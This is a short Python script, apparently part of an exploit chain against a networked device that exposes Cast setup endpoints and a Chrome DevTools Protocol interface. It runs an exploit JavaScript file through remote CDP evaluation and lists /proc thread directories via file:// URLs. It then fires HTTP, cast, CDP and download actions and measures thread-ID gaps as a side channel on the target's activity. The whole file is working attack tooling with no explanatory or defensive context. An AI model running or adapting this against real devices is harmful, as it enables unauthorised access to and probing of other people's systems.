import subprocess, json, time, sys
def run(cmd, timeout=15):
    try: return subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout).stdout
    except subprocess.TimeoutExpired: return ''
def tids(g):
    out=run(f"node /tmp/list_dir2.mjs 'file:///proc/{g}/task/' 500", 10)
    try: return set(int(x) for x in json.loads(out.strip().splitlines()[-1]).get('names',[]) if x.isdigit())
    except Exception: return set()
def spawn5():
    return run('timeout 15 node /tmp/cdp_eval.mjs "$(cat /tmp/exploit_spawn_threads5.js)"', 16)
def action(name):
    if name=='http': run("curl -s -m 5 http://192.168.9.96:8008/setup/eureka_info >/dev/null",6)
    elif name=='http2': run("curl -s -m 5 http://192.168.9.96:8008/setup/eureka_info >/dev/null; curl -s -m 5 http://192.168.9.96:8008/setup/eureka_info >/dev/null",12)
    elif name=='https': run("curl -sk -m 5 https://192.168.9.96:8443/setup/eureka_info >/dev/null",6)
    elif name=='cast': run("timeout 10 python3 /tmp/cast_status.py >/dev/null 2>&1",11)
    elif name=='cdp': run("timeout 10 node /tmp/cdp_eval.mjs '1+1' >/dev/null 2>&1",11)
    elif name=='dl': run("timeout 20 node /tmp/cdp_dl_bin_events.mjs /tmp/empty 'zz_probe' /data/chrome >/dev/null 2>&1",21)
    elif name=='none': pass
if __name__=='__main__':
    g=int(sys.argv[1]); act=sys.argv[2]
    b=tids(g)
    spawn5(); time.sleep(0.4)
    a=tids(g); t1=sorted(a-b)
    action(act)
    spawn5(); time.sleep(0.4)
    c=tids(g); t2=sorted(c-a)
    print(json.dumps({'act':act,'t1':t1,'t2':t2,'K':(t2[0]-t1[-1]-1) if (t1 and t2) else None}))
